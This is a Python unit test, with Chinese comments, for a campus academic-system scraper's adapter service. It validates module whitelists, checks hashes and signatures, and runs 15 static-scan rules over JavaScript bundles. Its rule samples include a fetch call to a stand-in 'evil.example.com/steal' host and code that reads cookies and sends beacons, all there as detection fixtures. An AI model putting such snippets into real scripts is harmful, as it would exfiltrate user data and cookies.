"""T-004 采集适配包校验测试：modules_spec 白名单、bundle_js 15 条静态扫描、
适配包哈希不符拒载（R-02、R-16、R-17、RISK-20）。"""
from __future__ import annotations

import base64
import tempfile
import unittest
from pathlib import Path

from cloud.adapters import (
    adapter_sha256,
    publish_adapters,
    scan_bundle_js,
    validate_config_overrides,
    validate_modules_spec,
)
from cloud.config import load_settings
from cloud.db import connect, init_db
from cloud.ed25519 import publickey, sign
from cloud.protocol import CloudError

SEED = bytes.fromhex("aa" * 32)
PUB_HEX = publickey(SEED).hex()

CLEAN_BUNDLE = (
    "function parse(htmlText, moduleSpec) {\n"
    "  var rows = [];\n"
    "  return { rows: rows, record_count: 0 };\n"
    "}\n"
)

RULE_SNIPPETS = {
    "eval_call": "var x = eval('1+1');",
    "new_function": "var f = new Function('a', 'return a');",
    "settimeout_str": "setTimeout('doIt()', 100);",
    "setinterval_str": "setInterval('tick()', 100);",
    "external_url": "fetch('https://evil.example.com/steal');",
    "send_beacon": "navigator.sendBeacon('/beacon');",
    "img_tag_str": "var s = '<img src=\"https://njwxt.swupl.edu.cn/x\">';",
    "new_image": "var i = new Image();",
    "read_cookie": "var c = document.cookie;",
    "storage_write": "localStorage.setItem('k', 'v');",
    "form_submit": "document.forms[0].submit();",
    "click_call": "btn.click();",
    "len_over_64k": "var pad = '" + "a" * 70000 + "';",
    "close_script_tag": "var s = '</script>';",
    "html_comment_open": "var s = '<!-- injected -->';",
}


def _module(key, method, path, parser_id="simple_table"):
    return {
        "module_key": key,
        "gnmkdm": "N100001",
        "menu_name": key + "菜单",
        "entry_path": path,
        "mode": "query_readonly",
        "query_method": method,
        "query_path": "/jwglxt" + path,
        "query_params": {"xnm": "{xnm}", "xqm": "{xqm}"},
        "body_template": "xnm={xnm}&xqm={xqm}&doType=list" if method == "POST" else None,
        "selectors": {"table": "#dataTable"},
        "column_map": {"课程名称": "name"},
        "expect_min_tables": 1,
        "parser_id": parser_id,
    }


def _biz(key, method, path):
    e = _module(key, method, path)
    e.pop("module_key")
    e["item_key"] = key
    return e


def _link(key):
    return {
        "item_key": key,
        "gnmkdm": "N200001",
        "menu_name": key + "入口",
        "entry_path": "/xkcx/xkmdcx_cxXkmdcxIndex.html",
        "mode": "link_only",
    }


def _make_spec():
    return {
        "modules": [
            _module("grades", "POST", "/kbcj/xscjcx_cxXskccjCx.html", "grades_table"),
            _module("xsxyqk", "GET", "/xsxj/xsxyqk_cxXsxyqkIndex.html", "xsxyqk_tables_and_summary"),
            _module("plan_courses", "GET", "/jxzxjhck/xsjhck_cxXsJhckIndex.html"),
            _module("timetable", "POST", "/kbdy/xskbdy_cxXsKbdyIndex.html", "timetable_grid_or_list"),
            _module("exams", "POST", "/xskbcx/xskbcx_cxXsKbcx.html", "exams_table"),
            _module("warning", "POST", "/xsxyyj/xsxyyj_cxXsXyyjIndex.html"),
            _module("biz_status", "GET", "/xkmd/xkmd_cxXkmdIndex.html"),
            _module("notices", "GET", "/xtgl/login_slogin.html", "notice_list"),
        ],
        "biz_items": [
            _biz("xkmd", "GET", "/xkmd/xkmd_cxXkmdIndex.html"),
            _biz("yxkc_filter_result", "GET", "/xkcx/yxkcFilter_cxYxkcFilter.html"),
            _biz("textbook_detail", "GET", "/jcdmx/jcdmx_cxJcdmxIndex.html"),
            _biz("textbook_fee", "GET", "/jcdjf/jcdjf_cxJcdjfIndex.html"),
            _biz("xyyj", "POST", "/xsxyyj/xsxyyj_cxXsXyyjIndex.html"),
            _biz("person_info", "GET", "/xsgrxx/xsgrxx_cxXsGrxxIndex.html"),
            _biz("thesis_grade", "GET", "/bylwcj/bylwcj_cxBylwcjIndex.html"),
        ],
        "link_only": [
            _link(k)
            for k in (
                "course_pre_select", "course_self_select", "xk_confirm", "bk_confirm",
                "cx_apply", "credit_apply", "major_change_fx", "thesis_flow",
            )
        ],
    }


class AdaptersValidationTests(unittest.TestCase):
    def test_modules_spec_whitelist_and_bundle_scan_15_rules(self):
        """modules_spec 白名单校验与 bundle_js 静态扫描 15 条规则"""
        # 合法 spec 通过（白名单 16 键、8/7/8 键集合、query_path 派生、doType=list）
        spec = _make_spec()
        validate_modules_spec(spec)
        validate_config_overrides({"sync.daily_round_cap": 6})  # 收紧方向合法

        # 根对象白名单外键
        bad = dict(spec)
        bad["evil"] = {}
        with self.assertRaises(CloudError) as cm:
            validate_modules_spec(bad)
        self.assertEqual(cm.exception.details["reason"], "root_keys_invalid")

        # 条目白名单外键
        spec2 = _make_spec()
        spec2["modules"][0]["oops"] = 1
        with self.assertRaises(CloudError) as cm:
            validate_modules_spec(spec2)
        self.assertEqual(cm.exception.details["reason"], "whitelist_key_violation")

        # modules 条目禁止 item_key
        spec3 = _make_spec()
        spec3["modules"][0]["item_key"] = "xkmd"
        with self.assertRaises(CloudError) as cm:
            validate_modules_spec(spec3)
        self.assertEqual(cm.exception.details["reason"], "key_namespace_violation")

        # 键集合不齐（8 模块缺一）
        spec4 = _make_spec()
        spec4["modules"].pop()
        with self.assertRaises(CloudError) as cm:
            validate_modules_spec(spec4)
        self.assertEqual(cm.exception.details["reason"], "modules_count_invalid")

        # link_only 禁止查询字段
        spec5 = _make_spec()
        spec5["link_only"][0]["query_method"] = "GET"
        with self.assertRaises(CloudError) as cm:
            validate_modules_spec(spec5)
        self.assertEqual(cm.exception.details["reason"], "link_only_shape_invalid")

        # POST doType 非 list
        spec6 = _make_spec()
        for e in spec6["modules"]:
            if e["query_method"] == "POST":
                e["body_template"] = "xnm=1&doType=save"
        with self.assertRaises(CloudError) as cm:
            validate_modules_spec(spec6)
        self.assertEqual(cm.exception.details["reason"], "doType_not_list")

        # 参数值含写操作关键词
        spec7 = _make_spec()
        spec7["modules"][0]["query_params"]["action"] = "submit"
        with self.assertRaises(CloudError) as cm:
            validate_modules_spec(spec7)
        self.assertEqual(cm.exception.details["reason"], "param_write_keyword")

        # config_overrides 白名单外键 / 放宽方向整单拒绝
        with self.assertRaises(CloudError):
            validate_config_overrides({"model.name": "x"})
        with self.assertRaises(CloudError):
            validate_config_overrides({"sync.daily_round_cap": 20})
        with self.assertRaises(CloudError):
            validate_config_overrides({"jwxt.min_interval_ms": 1000})
        with self.assertRaises(CloudError):
            validate_config_overrides({"sync.pre_ask_modules": ["biz_status"]})

        # bundle_js 15 条静态扫描规则：干净脚本 0 命中，15 条黑名单逐条命中
        self.assertEqual(scan_bundle_js(CLEAN_BUNDLE), [])
        self.assertIn("len_over_64k", scan_bundle_js("   "))  # 空脚本
        for rule, snippet in RULE_SNIPPETS.items():
            hits = scan_bundle_js(snippet)
            self.assertIn(rule, hits, f"规则 {rule} 未命中")

    def test_hash_mismatch_rejected(self):
        """适配包哈希不符拒载"""
        tmp = tempfile.TemporaryDirectory(prefix="campus_t004_adapter_")
        self.addCleanup(tmp.cleanup)
        tmp_dir = Path(tmp.name)
        settings = load_settings(
            {
                "CAMPUS_ADMIN_TOKEN": "x" * 40,
                "CLOUD_DB_PATH": str(tmp_dir / "adapter.db"),
                "QUOTA_DAILY_DEFAULT": "20",
                "ADAPTER_PUBLIC_KEY_HEX": PUB_HEX,
            }
        )
        init_db(settings.cloud_db_path, settings=settings)
        conn = connect(settings.cloud_db_path, settings=settings)
        try:
            # 合法签名包发布成功
            payload = {
                "modules_spec": _make_spec(),
                "bundle_js": CLEAN_BUNDLE,
                "sha256": adapter_sha256(_make_spec(), CLEAN_BUNDLE),
                "signature": base64.b64encode(
                    sign(SEED, bytes.fromhex(adapter_sha256(_make_spec(), CLEAN_BUNDLE)))
                ).decode("ascii"),
                "config_overrides": {},
                "min_app_version": "1.0.0",
            }
            result = publish_adapters(conn, settings, payload)
            self.assertEqual(result["version"], "0.0.1")
            self.assertTrue(result["has_bundle_js"])

            # 篡改 sha256（包哈希不符）→ 400，线上版本不变
            bad_sha = dict(payload)
            bad_sha["sha256"] = "0" * 64
            with self.assertRaises(CloudError) as cm:
                publish_adapters(conn, settings, bad_sha)
            self.assertEqual(cm.exception.details["reason"], "sha256_mismatch")

            # 篡改 bundle_js 1 字节但沿用旧哈希 → 同样哈希不符拒绝
            tampered = dict(payload)
            tampered["bundle_js"] = CLEAN_BUNDLE.replace("rows", "rowz")
            with self.assertRaises(CloudError) as cm:
                publish_adapters(conn, settings, tampered)
            self.assertEqual(cm.exception.details["reason"], "sha256_mismatch")

            # 伪造签名 → 验签失败拒绝
            forged = dict(payload)
            sig = bytearray(base64.b64decode(payload["signature"]))
            sig[10] ^= 0x01
            forged["signature"] = base64.b64encode(bytes(sig)).decode("ascii")
            with self.assertRaises(CloudError) as cm:
                publish_adapters(conn, settings, forged)
            self.assertEqual(cm.exception.details["reason"], "signature_invalid")

            # 三次拒绝均未入库：线上版本仍为 0.0.1 且仅 1 行
            row = conn.execute(
                "SELECT version, is_active FROM cloud_adapters"
            ).fetchall()
            self.assertEqual(len(row), 1)
            self.assertEqual(row[0]["version"], "0.0.1")
            self.assertEqual(row[0]["is_active"], 1)
        finally:
            conn.close()


if __name__ == "__main__":
    unittest.main()
